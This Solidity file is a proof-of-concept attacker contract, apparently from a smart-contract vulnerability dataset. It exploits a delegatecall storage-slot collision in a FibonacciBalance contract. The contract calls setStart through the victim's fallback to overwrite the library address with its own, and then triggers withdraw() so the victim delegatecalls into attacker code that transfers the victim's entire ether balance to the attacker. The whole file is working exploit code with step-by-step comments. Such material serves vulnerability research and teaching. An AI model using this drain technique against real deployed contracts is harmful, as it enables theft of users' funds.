pragma solidity ^0.4.24;

import "../dataset/access_control/FibonacciBalance.sol";

// Proof-of-concept attacker for the delegatecall / storage-collision
// access-control bug in FibonacciBalance.
//
// The victim's fallback forwards arbitrary calldata via delegatecall to
// `fibonacciLibrary`. Because FibonacciLib's first storage slot (`start`)
// collides with FibonacciBalance's first storage slot (`fibonacciLibrary`),
// an attacker can call setStart(uint256) through the fallback to overwrite
// `fibonacciLibrary` with the attacker's own address. The next withdraw()
// then delegatecalls into this contract's setFibonacci(), running attacker
// code in the victim's context and draining all ether.
contract FibonacciAttack {
    FibonacciBalance public victim;

    constructor(address _victim) public {
        victim = FibonacciBalance(_victim);
    }

    function attack() public {
        // Step 1: overwrite victim slot0 (fibonacciLibrary) with our address
        // by abusing the fallback -> delegatecall(setStart(uint256)).
        bytes4 sel = bytes4(keccak256("setStart(uint256)"));
        bool ok = address(victim).call(abi.encodeWithSelector(sel, uint256(address(this))));
        require(ok);

        // Step 2: withdraw() now delegatecalls into OUR setFibonacci(),
        // executing in the victim's storage/balance context.
        victim.withdraw();
    }

    // Executed via delegatecall from the hijacked withdraw(). Here `this` is
    // the victim and msg.sender (preserved by delegatecall) is this attacker
    // contract, so we forward the victim's whole balance to ourselves.
    function setFibonacci(uint) public {
        msg.sender.transfer(address(this).balance);
    }

    // accept drained ether
    function() public payable {}
}
